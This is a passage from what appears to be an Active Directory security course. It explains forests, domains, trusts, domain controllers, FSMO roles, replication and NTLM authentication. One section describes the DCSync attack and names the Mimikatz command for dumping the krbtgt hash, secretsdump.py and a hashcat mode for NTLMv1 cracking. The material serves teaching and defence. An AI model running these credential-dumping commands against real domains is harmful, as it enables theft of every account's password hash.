# ACTIVE DIRECTORY SECURITY FUNDAMENTALS — Complete Zero-to-Hero Guide

> **Module**: NCSCJO — Active Directory Security
> **Scope**: AD Foundations, Authentication Protocols, Kerberos Internals, Credential Attacks, Ticket Attacks, Tools, Defense & Hardening
> **Level**: Beginner to Advanced to Expert
> **Goal**: Master every Active Directory concept and attack technique from absolute zero to professional-grade expertise
> **Version**: 1.0 — Complete Edition

---

# Table of Contents

```
PART I   — ACTIVE DIRECTORY FOUNDATIONS
  1.  What Is Active Directory — The Absolute Basics
  2.  Domains — The Building Block of AD
  3.  Domain Controller (DC) — The Brain of Active Directory

PART II  — AUTHENTICATION PROTOCOLS
  4.  NTLM — NT LAN Manager Authentication
  5.  Kerberos — The Gold Standard of Authentication

PART III — KERBEROS DEEP DIVE — INTERNALS & COMPONENTS
  6.  KDC — Key Distribution Center
  7.  AS — Authentication Server (Authentication Service)
  8.  TGT — Ticket Granting Ticket
  9.  TGS — Ticket Granting Server (Ticket Granting Service)

PART IV  — THE AD DATABASE
  10. NTDS.dit — The Crown Jewels of Active Directory

PART V   — CREDENTIAL & HASH ATTACKS
  11. PTH — Pass-The-Hash Attack
  12. AS-REP — Authentication Server Response
  13. AS-REP Roasting — Exploiting Pre-Authentication Weakness

PART VI  — TICKET-BASED ATTACKS
  14. Kerberoasting — Cracking Service Tickets Offline
  15. Golden Ticket — Forging the Master Key
  16. Silver Ticket — Forging Service-Level Access
  17. PTT — Pass-The-Ticket Attack
  18. OPTH — OverPass-The-Hash (Pass-The-Key)

PART VII — TOOLS & WEAPONIZATION
  19. Mimikatz — The Swiss Army Knife of AD Attacks

PART VIII— DEFENSE, DETECTION & MASTERY
  20. Active Directory Hardening — Comprehensive Defense Guide
  21. Detection & Monitoring — Catching AD Attacks
  22. AD Attack Kill Chain — End-to-End Attack Flow
  23. Hands-On Labs & Scenarios
  24. Interview Questions — Prove Your AD Mastery
  25. Comprehensive AD Security Glossary
  26. Final Consolidated Review — The Big Picture
```

---

# PART I — ACTIVE DIRECTORY FOUNDATIONS

---

# 1. What Is Active Directory — The Absolute Basics

## 1.1 Definition

```
WHAT IS ACTIVE DIRECTORY?

  Active Directory (AD) is Microsoft's directory service for Windows
  domain networks. It is a centralized database and set of services
  that connect users with the network resources they need to get
  their work done.

  Think of Active Directory as the PHONE BOOK + SECURITY GUARD +
  BUILDING MANAGER of an entire organization, all rolled into one.

  Active Directory stores information about:
    - User accounts (names, passwords, permissions)
    - Computer accounts (workstations, servers)
    - Groups (collections of users/computers)
    - Policies (rules that govern behavior)
    - Network resources (printers, file shares, applications)

THE REAL-WORLD ANALOGY:

  Think of Active Directory like a CORPORATE BUILDING SYSTEM:

  ┌────────────────────────┬──────────────────────────────────────────┐
  │ Corporate Building     │ Active Directory                         │
  ├────────────────────────┼──────────────────────────────────────────┤
  │ Employee Badge         │ User Account                             │
  │ Badge Number           │ Security Identifier (SID)                │
  │ Building Directory     │ Active Directory Database (NTDS.dit)     │
  │ Security Guard         │ Domain Controller                        │
  │ Badge Scanner          │ Authentication Protocol (Kerberos/NTLM)  │
  │ Access Card Levels     │ Group Memberships & Permissions          │
  │ Building Manager       │ Domain Administrator                     │
  │ Master Key             │ krbtgt Account Hash                      │
  │ Visitor Pass           │ Kerberos Ticket (TGT/TGS)               │
  │ Floor/Department       │ Organizational Unit (OU)                 │
  │ Corporate HQ           │ Forest Root Domain                       │
  │ Branch Offices         │ Child Domains                            │
  │ Inter-company Trust    │ Domain Trust Relationship                │
  │ Building Rules         │ Group Policy Objects (GPOs)              │
  │ Security Camera Log    │ Windows Event Logs                       │
  └────────────────────────┴──────────────────────────────────────────┘

  Just as an employee badges into a building once and can then access
  all authorized floors without re-scanning, Active Directory provides
  SINGLE SIGN-ON (SSO) — authenticate once, access everything you are
  permitted to use.

  The analogy extends deeper:
  - A STOLEN BADGE lets someone impersonate an employee. A STOLEN
    HASH lets an attacker impersonate a user (Pass-The-Hash).
  - A FORGED MASTER KEY opens every door. A GOLDEN TICKET grants
    access to everything in the domain.
  - The BUILDING DIRECTORY contains every employee record. NTDS.dit
    contains every user's password hash.
```

## 1.2 Why Active Directory Exists — The Business Case

```
WHY DO ORGANIZATIONS USE ACTIVE DIRECTORY?

  1. CENTRALIZED AUTHENTICATION:
     Without AD: Every server has its own user database.
     100 servers = 100 separate logins for each user.
     With AD: ONE login grants access to ALL authorized resources.
     10,000 employees managed from a single directory.

  2. SINGLE SIGN-ON (SSO):
     Log in once to your workstation in the morning.
     Access email, file shares, intranet, printers — no re-login.
     Kerberos tickets handle authorization transparently.

  3. CENTRALIZED POLICY MANAGEMENT:
     Group Policy Objects (GPOs) enforce rules across ALL machines:
     - Password complexity requirements
     - Screen lock timeouts
     - Software installation
     - Firewall rules
     - USB device restrictions
     One policy change instantly applies to 10,000 machines.

  4. ORGANIZED RESOURCE MANAGEMENT:
     Organizational Units (OUs) structure the company:
     - OU=Sales, OU=Engineering, OU=Finance
     Different policies for different departments.
     Delegated administration — Sales manager manages Sales users.

  5. SCALABILITY:
     From 10 users in a startup to 500,000 users in a multinational.
     Multi-domain, multi-forest architectures for global enterprises.

  SECURITY PERSPECTIVE:
     Every benefit of AD is also a potential ATTACK VECTOR:
     Centralized authentication → Compromise DC = Compromise everything
     Single Sign-On → Stolen ticket = Access without password
     Centralized policies → Modify GPO = Push malware to all machines
     Organized resources → LDAP enumeration reveals entire structure
     Scalability → Larger attack surface, more trust relationships

     Active Directory is the #1 TARGET in enterprise attacks.
     Over 95% of Fortune 500 companies use Active Directory.
     If you compromise AD, you own the entire organization.
```

## 1.3 AD Components Overview

```
ACTIVE DIRECTORY STRUCTURAL COMPONENTS:

  ┌──────────────┬─────────────────────────────────────────────────────┐
  │ Component    │ Description                                         │
  ├──────────────┼─────────────────────────────────────────────────────┤
  │ Forest       │ The TOP-LEVEL container. Security boundary.        │
  │              │ A forest contains one or more domain trees.         │
  │              │ All domains in a forest share a common schema,     │
  │              │ global catalog, and trust relationships.            │
  │              │ THE forest IS the security boundary, not the domain.│
  ├──────────────┼─────────────────────────────────────────────────────┤
  │ Tree         │ A collection of domains sharing a contiguous       │
  │              │ namespace. Example: corp.com → sales.corp.com →    │
  │              │ us.sales.corp.com. Parent-child trust automatic.   │
  ├──────────────┼─────────────────────────────────────────────────────┤
  │ Domain       │ The CORE administrative boundary. Contains users,  │
  │              │ computers, groups, policies. Has its own DC(s).    │
  │              │ Example: corp.com or sales.corp.com                 │
  ├──────────────┼─────────────────────────────────────────────────────┤
  │ OU           │ Organizational Unit — A container within a domain. │
  │              │ Used to organize objects and apply Group Policies.  │
  │              │ Example: OU=Finance, OU=Servers, OU=Admins         │
  ├──────────────┼─────────────────────────────────────────────────────┤
  │ Object       │ ANY item stored in AD: User, Computer, Group,     │
  │              │ Printer, Contact, Shared Folder. Every object has  │
  │              │ attributes (name, SID, memberOf, etc.).            │
  ├──────────────┼─────────────────────────────────────────────────────┤
  │ Schema       │ The BLUEPRINT defining what object types can exist │
  │              │ and what attributes each type has. Forest-wide.    │
  │              │ Modifying schema = high-risk operation.            │
  ├──────────────┼─────────────────────────────────────────────────────┤
  │ Global       │ A partial replica of ALL objects in ALL domains    │
  │ Catalog (GC) │ within the forest. Enables forest-wide searches.  │
  │              │ Used by Kerberos for cross-domain authentication.  │
  ├──────────────┼─────────────────────────────────────────────────────┤
  │ Site         │ Represents a PHYSICAL location. Controls DC        │
  │              │ replication topology and client-DC affinity.       │
  │              │ Example: "New York Office", "London Data Center"   │
  ├──────────────┼─────────────────────────────────────────────────────┤
  │ GPO          │ Group Policy Object — A set of rules/settings     │
  │              │ applied to users and/or computers in an OU.        │
  │              │ Controls everything from wallpaper to firewall.    │
  └──────────────┴─────────────────────────────────────────────────────┘
```

```mermaid
graph TD
    A["🌲 FOREST<br/>corp.com<br/>(Security Boundary)"] --> B["🌳 TREE 1<br/>corp.com"]
    A --> C["🌳 TREE 2<br/>partner.com"]
    B --> D["📁 DOMAIN<br/>corp.com<br/>(Root Domain)"]
    B --> E["📁 DOMAIN<br/>sales.corp.com<br/>(Child Domain)"]
    B --> F["📁 DOMAIN<br/>eng.corp.com<br/>(Child Domain)"]
    C --> G["📁 DOMAIN<br/>partner.com<br/>(Tree Root)"]
    D --> H["📂 OU=Admins"]
    D --> I["📂 OU=Servers"]
    E --> J["📂 OU=Sales Users"]
    E --> K["📂 OU=Sales Computers"]
    H --> L["👤 User Objects"]
    I --> M["🖥️ Computer Objects"]
    J --> N["👤 User Objects"]

    style A fill:#1a1a2e,stroke:#e94560,color:#fff
    style B fill:#16213e,stroke:#0f3460,color:#fff
    style C fill:#16213e,stroke:#0f3460,color:#fff
    style D fill:#0f3460,stroke:#533483,color:#fff
    style E fill:#0f3460,stroke:#533483,color:#fff
    style F fill:#0f3460,stroke:#533483,color:#fff
    style G fill:#0f3460,stroke:#533483,color:#fff
```

## 1.4 AD Logical vs Physical Structure

```
LOGICAL STRUCTURE vs PHYSICAL STRUCTURE:

  Active Directory separates LOGICAL organization from PHYSICAL topology.

  LOGICAL STRUCTURE (How you organize objects):
    Forest → Trees → Domains → OUs → Objects
    Designed around business structure (departments, regions).
    Independent of physical network layout.

  PHYSICAL STRUCTURE (Where things actually run):
    Sites → Subnets → Domain Controllers → Replication Links
    Designed around network topology (offices, data centers).
    Controls replication frequency and client authentication.

  ┌────────────────────────┬────────────────────────────────────────┐
  │ Logical                │ Physical                               │
  ├────────────────────────┼────────────────────────────────────────┤
  │ Forest                 │ Sites                                  │
  │ Tree                   │ Subnets                                │
  │ Domain                 │ Domain Controllers                     │
  │ Organizational Unit    │ Replication Links                      │
  │ Objects (Users, etc.)  │ Global Catalog Servers                 │
  ├────────────────────────┼────────────────────────────────────────┤
  │ Organized by BUSINESS  │ Organized by NETWORK TOPOLOGY          │
  │ "Sales Department"     │ "New York Data Center"                 │
  └────────────────────────┴────────────────────────────────────────┘

  WHY THIS MATTERS FOR SECURITY:
    An attacker enumerating AD sees the LOGICAL structure.
    They discover domains, OUs, groups, trust relationships.
    Understanding the PHYSICAL structure helps them identify
    which DC to target, which site has weaker controls,
    and where replication delays create attack windows.
```

## 1.5 Key AD Services

```
ACTIVE DIRECTORY SERVICES:

  Microsoft offers FIVE Active Directory services:

  ┌──────────┬──────────────────────────────────────────────────────┐
  │ Service  │ Description                                          │
  ├──────────┼──────────────────────────────────────────────────────┤
  │ AD DS    │ Active Directory Domain Services — THE CORE.        │
  │          │ Stores directory data, manages authentication,      │
  │          │ handles user logon, directory searches, policies.   │
  │          │ This is what people mean when they say "AD."        │
  ├──────────┼──────────────────────────────────────────────────────┤
  │ AD CS    │ Active Directory Certificate Services               │
  │          │ Provides PKI (Public Key Infrastructure).           │
  │          │ Issues and manages digital certificates.            │
  │          │ Attack surface: ESC1-ESC13 (AD CS escalation).     │
  ├──────────┼──────────────────────────────────────────────────────┤
  │ AD FS    │ Active Directory Federation Services                │
  │          │ Provides Single Sign-On across organizations.       │
  │          │ Uses claims-based authentication (SAML, OAuth).     │
  │          │ Attack: Golden SAML attack.                         │
  ├──────────┼──────────────────────────────────────────────────────┤
  │ AD LDS   │ Active Directory Lightweight Directory Services     │
  │          │ A lightweight version of AD DS for applications     │
  │          │ that need LDAP directory without full AD.           │
  ├──────────┼──────────────────────────────────────────────────────┤
  │ AD RMS   │ Active Directory Rights Management Services         │
  │          │ Protects documents with encryption and access rules.│
  │          │ Controls who can read, print, forward, edit docs.   │
  └──────────┴──────────────────────────────────────────────────────┘

  For this course, we focus primarily on AD DS — this is where
  Kerberos, NTLM, Domain Controllers, NTDS.dit, and all the
  major attacks (Golden Ticket, Kerberoasting, PTH) live.
```

---

# 2. Domains — The Building Block of AD

## 2.1 What Is a Domain

```
WHAT IS AN ACTIVE DIRECTORY DOMAIN?

  A domain is the CORE ADMINISTRATIVE BOUNDARY in Active Directory.
  It is a logical group of objects (users, computers, groups) that
  share a common directory database, security policies, and trust
  relationships with other domains.

  REAL-WORLD ANALOGY:
    A domain is like a COUNTRY:
    - Has its own government (Domain Controller)
    - Has its own laws (Group Policies)
    - Has its own citizens (Users & Computers)
    - Has its own passport system (Kerberos/NTLM)
    - Can have diplomatic relations with other countries (Trusts)
    - Has its own census database (NTDS.dit)

  DOMAIN NAME:
    Every domain has a DNS name: corp.com, sales.corp.com
    Every domain has a NetBIOS name: CORP, SALES
    The DNS name is used by Kerberos.
    The NetBIOS name is used by legacy NTLM.

  WHAT A DOMAIN PROVIDES:
    ✓ Authentication boundary — Users authenticate to their domain
    ✓ Replication boundary — Domain data replicates between its DCs
    ✓ Administration boundary — Admins manage their own domain
    ✗ Security boundary — A domain is NOT a security boundary
      The FOREST is the security boundary. Admin in one domain
      can potentially escalate to control the entire forest.
```

## 2.2 Domain Structure

```
DOMAIN HIERARCHY:

  FOREST ROOT DOMAIN:
    The first domain created in a forest becomes the Forest Root.
    It holds special privileged groups:
    - Enterprise Admins (forest-wide admin)
    - Schema Admins (can modify AD schema)
    This domain can NEVER be removed without rebuilding the forest.

  CHILD DOMAINS:
    Created under an existing domain.
    Example: sales.corp.com is a child of corp.com
    Automatic two-way transitive trust with parent.

  TREE ROOT DOMAINS:
    A new tree in the same forest with a different namespace.
    Example: partner.com in the same forest as corp.com
    Connected via tree-root trust (transitive).

  EXAMPLE HIERARCHY:

    corp.com (Forest Root)
    ├── sales.corp.com (Child Domain)
    │   └── us.sales.corp.com (Grandchild Domain)
    ├── eng.corp.com (Child Domain)
    └── [Tree Root Trust]
        └── partner.com (Separate Tree)
            └── dev.partner.com (Child of partner.com)
```

## 2.3 Domain Trust Types

```
TRUST RELATIONSHIPS — HOW DOMAINS COMMUNICATE:

  A trust is a RELATIONSHIP between two domains that allows users
  in one domain to access resources in another domain.

  ┌─────────────────┬──────────────────────────────────────────────────┐
  │ Trust Type       │ Description                                     │
  ├─────────────────┼──────────────────────────────────────────────────┤
  │ Parent-Child     │ AUTOMATIC. Two-way transitive.                 │
  │                  │ Created when a child domain is added.           │
  │                  │ corp.com ↔ sales.corp.com                       │
  ├─────────────────┼──────────────────────────────────────────────────┤
  │ Tree-Root        │ AUTOMATIC. Two-way transitive.                 │
  │                  │ Created when a new tree joins the forest.       │
  │                  │ corp.com ↔ partner.com                          │
  ├─────────────────┼──────────────────────────────────────────────────┤
  │ Shortcut         │ MANUAL. Speeds up authentication between       │
  │                  │ two domains in the same forest that are far     │
  │                  │ apart in the trust path. Two-way transitive.    │
  ├─────────────────┼──────────────────────────────────────────────────┤
  │ External         │ MANUAL. One-way or two-way. NON-transitive.    │
  │                  │ Connects to a domain outside the forest.        │
  │                  │ Uses NTLM (not Kerberos by default).           │
  ├─────────────────┼──────────────────────────────────────────────────┤
  │ Forest           │ MANUAL. One-way or two-way. Transitive.        │
  │                  │ Connects two separate forests.                  │
  │                  │ Enables Kerberos across forest boundaries.      │
  ├─────────────────┼──────────────────────────────────────────────────┤
  │ Realm            │ MANUAL. Connects AD to non-Windows Kerberos    │
  │                  │ realm (e.g., MIT Kerberos on Linux).            │
  └─────────────────┴──────────────────────────────────────────────────┘

  TRANSITIVE vs NON-TRANSITIVE:
    Transitive: If A trusts B and B trusts C, then A trusts C.
    Non-transitive: If A trusts B and B trusts C, A does NOT trust C.

  ONE-WAY vs TWO-WAY:
    One-way: Domain A trusts Domain B (B users can access A resources).
    Two-way: Both domains trust each other (mutual access).

  SECURITY IMPLICATIONS OF TRUSTS:
    - Trusts CREATE attack paths between domains
    - Compromise a child domain → escalate to forest root using
      SID History injection or intra-forest trust exploitation
    - NEVER trust a domain you don't fully control
    - External trusts should be audited regularly
    - SID Filtering should be enabled on external and forest trusts
```

```mermaid
graph LR
    A["corp.com<br/>(Forest Root)"] <-->|"Parent-Child<br/>Two-way Transitive"| B["sales.corp.com"]
    A <-->|"Parent-Child<br/>Two-way Transitive"| C["eng.corp.com"]
    A <-->|"Tree-Root Trust<br/>Two-way Transitive"| D["partner.com"]
    B <-->|"Shortcut Trust"| C
    A <-->|"Forest Trust<br/>Two-way"| E["external.com<br/>(Different Forest)"]

    style A fill:#e94560,stroke:#1a1a2e,color:#fff
    style B fill:#0f3460,stroke:#1a1a2e,color:#fff
    style C fill:#0f3460,stroke:#1a1a2e,color:#fff
    style D fill:#533483,stroke:#1a1a2e,color:#fff
    style E fill:#1a1a2e,stroke:#e94560,color:#fff
```

---

# 3. Domain Controller (DC) — The Brain of Active Directory

## 3.1 What Is a Domain Controller

```
WHAT IS A DOMAIN CONTROLLER?

  A Domain Controller (DC) is a SERVER that runs Active Directory
  Domain Services (AD DS). It is the BRAIN of the Active Directory
  network — it authenticates users, enforces policies, and stores
  the directory database.

  REAL-WORLD ANALOGY:
    If the domain is a COUNTRY, the Domain Controller is the
    GOVERNMENT HEADQUARTERS:
    - It has the citizen registry (NTDS.dit with all user data)
    - It issues passports (Kerberos tickets — TGT and TGS)
    - It verifies identity (authentication — Kerberos and NTLM)
    - It enforces laws (Group Policy Objects)
    - It talks to other government HQs (DC replication)

  WHAT A DOMAIN CONTROLLER DOES:
    ✓ Stores the NTDS.dit database (all users, hashes, groups)
    ✓ Handles Kerberos authentication (KDC runs on every DC)
    ✓ Handles NTLM authentication (fallback protocol)
    ✓ Processes LDAP queries (directory lookups)
    ✓ Applies and distributes Group Policy (GPOs)
    ✓ Replicates data to other DCs (multi-master replication)
    ✓ Provides DNS services (AD-integrated DNS)
    ✓ Manages trust relationships with other domains

  KEY PORTS ON A DOMAIN CONTROLLER:
    ┌──────────┬──────────┬─────────────────────────────────────────┐
    │ Port     │ Protocol │ Service                                  │
    ├──────────┼──────────┼─────────────────────────────────────────┤
    │ 53       │ TCP/UDP  │ DNS                                      │
    │ 88       │ TCP/UDP  │ Kerberos                                 │
    │ 135      │ TCP      │ RPC Endpoint Mapper                      │
    │ 139      │ TCP      │ NetBIOS Session Service                  │
    │ 389      │ TCP/UDP  │ LDAP                                     │
    │ 445      │ TCP      │ SMB                                      │
    │ 464      │ TCP/UDP  │ Kerberos Password Change                 │
    │ 636      │ TCP      │ LDAPS (LDAP over SSL)                    │
    │ 3268     │ TCP      │ Global Catalog (LDAP)                    │
    │ 3269     │ TCP      │ Global Catalog (LDAPS)                   │
    │ 3389     │ TCP      │ RDP (if enabled — should be restricted) │
    └──────────┴──────────┴─────────────────────────────────────────┘

  WHY DCs ARE THE #1 TARGET:
    "Compromise the Domain Controller = Own the entire domain."
    The DC holds NTDS.dit with EVERY user's password hash.
    The DC holds the krbtgt account hash (Golden Ticket).
    The DC processes ALL authentication requests.
    Attackers don't need to hack 10,000 workstations.
    They just need to compromise ONE Domain Controller.
```

## 3.2 FSMO Roles

```
FSMO — FLEXIBLE SINGLE MASTER OPERATIONS:

  While AD replication is MULTI-MASTER (any DC can process changes),
  some operations must be handled by only ONE DC to prevent conflicts.
  These are called FSMO roles (pronounced "FIZZ-mo").

  There are FIVE FSMO roles, split into two categories:

  FOREST-WIDE ROLES (One per forest):
  ─────────────────────────────────────
  ┌─────────────────────┬──────────────────────────────────────────┐
  │ Role                │ Function                                  │
  ├─────────────────────┼──────────────────────────────────────────┤
  │ Schema Master       │ Controls schema modifications.           │
  │                     │ Only ONE DC can change the schema.       │
  │                     │ Rarely transferred. High security.       │
  │                     │ If compromised: Attacker can modify the  │
  │                     │ definition of ALL objects in AD.         │
  ├─────────────────────┼──────────────────────────────────────────┤
  │ Domain Naming       │ Controls adding/removing domains in     │
  │ Master              │ the forest. Must be a Global Catalog.   │
  │                     │ If compromised: Attacker can add rogue  │
  │                     │ domains to the forest.                   │
  └─────────────────────┴──────────────────────────────────────────┘

  DOMAIN-WIDE ROLES (One per domain):
  ────────────────────────────────────
  ┌─────────────────────┬──────────────────────────────────────────┐
  │ Role                │ Function                                  │
  ├─────────────────────┼──────────────────────────────────────────┤
  │ PDC Emulator        │ THE most critical domain-level role.     │
  │                     │ Handles: Password changes (authoritative)│
  │                     │ Time synchronization (NTP source)        │
  │                     │ Account lockout processing                │
  │                     │ GPO editing (authoritative source)       │
  │                     │ If compromised: Attacker controls time,  │
  │                     │ passwords, and policies.                  │
  ├─────────────────────┼──────────────────────────────────────────┤
  │ RID Master          │ Allocates RID (Relative ID) pools to    │
  │                     │ DCs. Every security object gets a unique │
  │                     │ SID = DomainSID + RID.                   │
  │                     │ If exhausted: No new objects can be      │
  │                     │ created in the domain.                    │
  ├─────────────────────┼──────────────────────────────────────────┤
  │ Infrastructure      │ Handles cross-domain references.         │
  │ Master              │ Updates group memberships when members   │
  │                     │ from other domains change.               │
  │                     │ Should NOT be on a Global Catalog DC    │
  │                     │ (unless all DCs are GCs).                │
  └─────────────────────┴──────────────────────────────────────────┘
```

## 3.3 Global Catalog Server

```
GLOBAL CATALOG (GC):

  A Global Catalog server is a Domain Controller that holds a
  PARTIAL, READ-ONLY copy of ALL objects in ALL domains in the
  forest, plus a FULL copy of its own domain's objects.

  WHY IT EXISTS:
    Without GC, searching for a user in another domain would require
    querying that specific domain's DC. With GC, you can search the
    entire forest from a single query.

  WHAT IT STORES:
    Full replica of own domain + partial replica (subset of
    attributes) of every other domain in the forest.

  USED BY:
    - User logon (for Universal Group membership checks)
    - Kerberos (for cross-domain service ticket requests)
    - LDAP searches across the forest
    - Exchange Server (for address book lookups)

  PORTS:
    3268 (LDAP to GC)
    3269 (LDAPS to GC)

  SECURITY NOTE:
    Because GC contains data from ALL domains, compromising a GC
    server gives an attacker visibility into the entire forest
    structure, even if they only own one domain.
```

## 3.4 DC Replication

```
ACTIVE DIRECTORY REPLICATION:

  AD uses MULTI-MASTER REPLICATION — any DC can accept changes
  and replicate them to other DCs. This ensures:
  - High availability (no single point of failure)
  - Fault tolerance (if one DC dies, others have the data)
  - Geographic distribution (DCs in each office)

  REPLICATION TYPES:
  ┌────────────────────┬───────────────────────────────────────────┐
  │ Type               │ Description                                │
  ├────────────────────┼───────────────────────────────────────────┤
  │ Intra-site         │ Between DCs in the SAME site.             │
  │                    │ Fast, frequent (every 15 seconds by       │
  │                    │ default after change notification).       │
  │                    │ Uses RPC over TCP.                         │
  ├────────────────────┼───────────────────────────────────────────┤
  │ Inter-site         │ Between DCs in DIFFERENT sites.           │
  │                    │ Scheduled (every 180 minutes by default). │
  │                    │ Can use RPC or SMTP (for schema/config).  │
  │                    │ Compressed to save bandwidth.              │
  └────────────────────┴───────────────────────────────────────────┘

  SECURITY ATTACK — DCSync:
    DCSync is an attack where an attacker with sufficient
    privileges (Replicating Directory Changes) impersonates a
    Domain Controller and requests replication data.

    This allows the attacker to extract ANY user's password hash
    from NTDS.dit remotely — including the krbtgt hash.

    Tool: Mimikatz (lsadump::dcsync /user:krbtgt)
    Tool: Impacket (secretsdump.py)

    Defense:
    - Monitor for replication from non-DC machines
    - Alert on Event ID 4662 (directory object access)
    - Restrict "Replicating Directory Changes" permissions
    - Only Domain Controllers should have this right
```

## 3.5 RODC — Read-Only Domain Controller

```
READ-ONLY DOMAIN CONTROLLER (RODC):

  An RODC is a Domain Controller that holds a READ-ONLY copy
  of the AD database. It cannot process write operations.

  USE CASE:
    Branch offices with poor physical security.
    If an attacker steals the RODC, they get limited data.

  KEY FEATURES:
    - Read-only NTDS.dit (no password changes processed locally)
    - Filtered attribute set (sensitive data excluded)
    - Password Replication Policy (PRP) controls which passwords
      are cached on the RODC
    - Unidirectional replication (receives from writable DCs only)
    - Local admin role (branch IT can manage without domain admin)

  SECURITY NOTES:
    Even though RODC is "read-only," an attacker who compromises
    it can still:
    - Retrieve cached credentials (accounts in PRP Allow list)
    - Enumerate AD objects (still has full LDAP read access)
    - Intercept authentication if they control DNS

    Best Practice: Cache ONLY branch office user credentials.
    NEVER cache Domain Admin or privileged account passwords.
```

```mermaid
graph TD
    subgraph "Headquarters (Full DCs)"
        DC1["🖥️ DC1<br/>Writable DC<br/>FSMO: PDC Emulator"]
        DC2["🖥️ DC2<br/>Writable DC<br/>Global Catalog"]
    end
    subgraph "Branch Office (RODC)"
        RODC1["🖥️ RODC<br/>Read-Only DC<br/>Cached Credentials Only"]
    end
    DC1 <-->|"Bi-directional<br/>Replication"| DC2
    DC1 -->|"One-way<br/>Replication"| RODC1
    DC2 -->|"One-way<br/>Replication"| RODC1

    style DC1 fill:#e94560,stroke:#1a1a2e,color:#fff
    style DC2 fill:#e94560,stroke:#1a1a2e,color:#fff
    style RODC1 fill:#0f3460,stroke:#e94560,color:#fff
```

---

# PART II — AUTHENTICATION PROTOCOLS

---

# 4. NTLM — NT LAN Manager Authentication

## 4.1 What Is NTLM

```
NTLM — NT LAN MANAGER AUTHENTICATION:

  NTLM is Microsoft's LEGACY authentication protocol. It was the
  default authentication mechanism in Windows NT and was replaced
  by Kerberos starting with Windows 2000.

  Despite being replaced over 25 years ago, NTLM is STILL widely
  used and supported for backward compatibility.

  REAL-WORLD ANALOGY:
    NTLM is like proving your identity with a CHALLENGE QUESTION:

    Guard:  "Prove you are John Smith."
    You:    "Ask me a question only John would know the answer to."
    Guard:  "What is the result of encrypting THIS random number
             with John's password hash?"
    You:    [Encrypts the challenge with your password hash]
    Guard:  [Verifies by doing the same operation]
    Guard:  "Match! You may enter."

    The key insight: YOUR PASSWORD NEVER TRAVELS OVER THE NETWORK.
    Instead, the HASH of your password is used to encrypt a challenge.

    BUT: If an attacker steals the HASH, they can answer the challenge
    too — WITHOUT ever knowing the actual password. This is the
    foundation of PASS-THE-HASH attacks.

  NTLM HASH FORMAT:
    The NTLM hash is an MD4 hash of the user's Unicode password.
    Example: aad3b435b51404eeaad3b435b51404ee:e19ccf75ee54e06b06a5907af13cef42
             ^^ LM Hash (usually empty)    ^^ NT Hash (the real hash)

    The LM hash is the legacy LAN Manager hash (extremely weak).
    Modern systems disable LM hash storage.
    The NT hash is what's used in NTLM authentication and PTH.
```

## 4.2 NTLM Authentication Flow

```
NTLM AUTHENTICATION — THREE-STEP CHALLENGE-RESPONSE:

  There are TWO scenarios for NTLM authentication:

  SCENARIO 1 — INTERACTIVE (Local Logon):
    User logs into a workstation directly.
    The workstation has the password hash (SAM database).
    No network traffic needed for local authentication.

  SCENARIO 2 — NETWORK (Accessing a Remote Resource):
    User accesses a resource on another server.
    The server must verify the user's identity.
    This involves a 3-step challenge-response with the DC.

  NTLM NETWORK AUTHENTICATION FLOW:

    Step 1 — NEGOTIATE (Type 1 Message):
      Client → Server: "I want to authenticate. Here are the
      NTLM features I support."

    Step 2 — CHALLENGE (Type 2 Message):
      Server → Client: "Here is a random 8-byte CHALLENGE.
      Prove your identity by encrypting this with your hash."

    Step 3 — AUTHENTICATE (Type 3 Message):
      Client: Takes the challenge, encrypts it using the NTLM
      hash of the user's password, sends the RESPONSE.
      Client → Server: "Here is the encrypted challenge (response),
      my username, and domain."

      Server forwards the username, challenge, and response to the DC.
      DC looks up the user's hash in NTDS.dit.
      DC encrypts the same challenge with the stored hash.
      DC compares: If match → SUCCESS. If no match → FAILURE.

  ┌──────────┐                    ┌──────────┐                ┌──────┐
  │  CLIENT  │                    │  SERVER  │                │  DC  │
  └────┬─────┘                    └────┬─────┘                └──┬───┘
       │                               │                         │
       │──── 1. NEGOTIATE ────────────>│                         │
       │     "I want to authenticate"  │                         │
       │                               │                         │
       │<─── 2. CHALLENGE ────────────│                         │
       │     "Encrypt this random      │                         │
       │      8-byte number"           │                         │
       │                               │                         │
       │──── 3. RESPONSE ────────────>│                         │
       │     "Here is encrypted        │                         │
       │      challenge + username"    │                         │
       │                               │                         │
       │                               │──── Forward to DC ────>│
       │                               │    user + challenge     │
       │                               │    + response           │
       │                               │                         │
       │                               │<─── Verify ───────────│
       │                               │    SUCCESS or FAILURE   │
       │                               │                         │
       │<─── ACCESS GRANTED ──────────│                         │
       │     or DENIED                 │                         │
```

```mermaid
sequenceDiagram
    participant C as 👤 Client
    participant S as 🖥️ Server
    participant DC as 🏛️ Domain Controller

    C->>S: 1. NEGOTIATE (Type 1)<br/>"I want to authenticate"
    S->>C: 2. CHALLENGE (Type 2)<br/>Random 8-byte challenge
    Note over C: Encrypts challenge<br/>with NTLM hash
    C->>S: 3. AUTHENTICATE (Type 3)<br/>Username + Response
    S->>DC: Forward: Username + Challenge + Response
    Note over DC: Looks up user hash<br/>in NTDS.dit<br/>Encrypts same challenge<br/>Compares results
    DC->>S: ✅ SUCCESS or ❌ FAILURE
    S->>C: Access Granted / Denied
```

## 4.3 NTLMv1 vs NTLMv2

```
NTLM VERSIONS:

  ┌────────────┬─────────────────────────────────────────────────────┐
  │ Feature    │ NTLMv1                 │ NTLMv2                     │
  ├────────────┼────────────────────────┼────────────────────────────┤
  │ Released   │ Windows NT 3.1 (1993)  │ Windows NT 4.0 SP4 (1998) │
  ├────────────┼────────────────────────┼────────────────────────────┤
  │ Challenge  │ 8-byte server          │ 8-byte server + variable  │
  │            │ challenge only         │ client challenge           │
  ├────────────┼────────────────────────┼────────────────────────────┤
  │ Hash Algo  │ DES-based              │ HMAC-MD5                   │
  │            │ (weak, crackable)      │ (stronger, more complex)  │
  ├────────────┼────────────────────────┼────────────────────────────┤
  │ Replay     │ Vulnerable             │ Resistant (client nonce   │
  │ Protection │                        │ + timestamp)              │
  ├────────────┼────────────────────────┼────────────────────────────┤
  │ Security   │ CRITICALLY WEAK        │ Better but still flawed   │
  │ Rating     │ NEVER USE              │ Use only when Kerberos    │
  │            │                        │ is not available           │
  └────────────┴────────────────────────┴────────────────────────────┘

  WHY NTLMv1 IS DANGEROUS:
    NTLMv1 responses can be cracked to recover the NT hash.
    Tool: hashcat -m 5500 (NTLMv1) — crackable in minutes.

  WHY NTLMv2 IS STILL NOT GREAT:
    NTLMv2 responses cannot easily be cracked to recover the hash,
    BUT they can be RELAYED to another service (NTLM Relay Attack).
    NTLMv2 also has no mutual authentication — the server never
    proves ITS identity to the client.
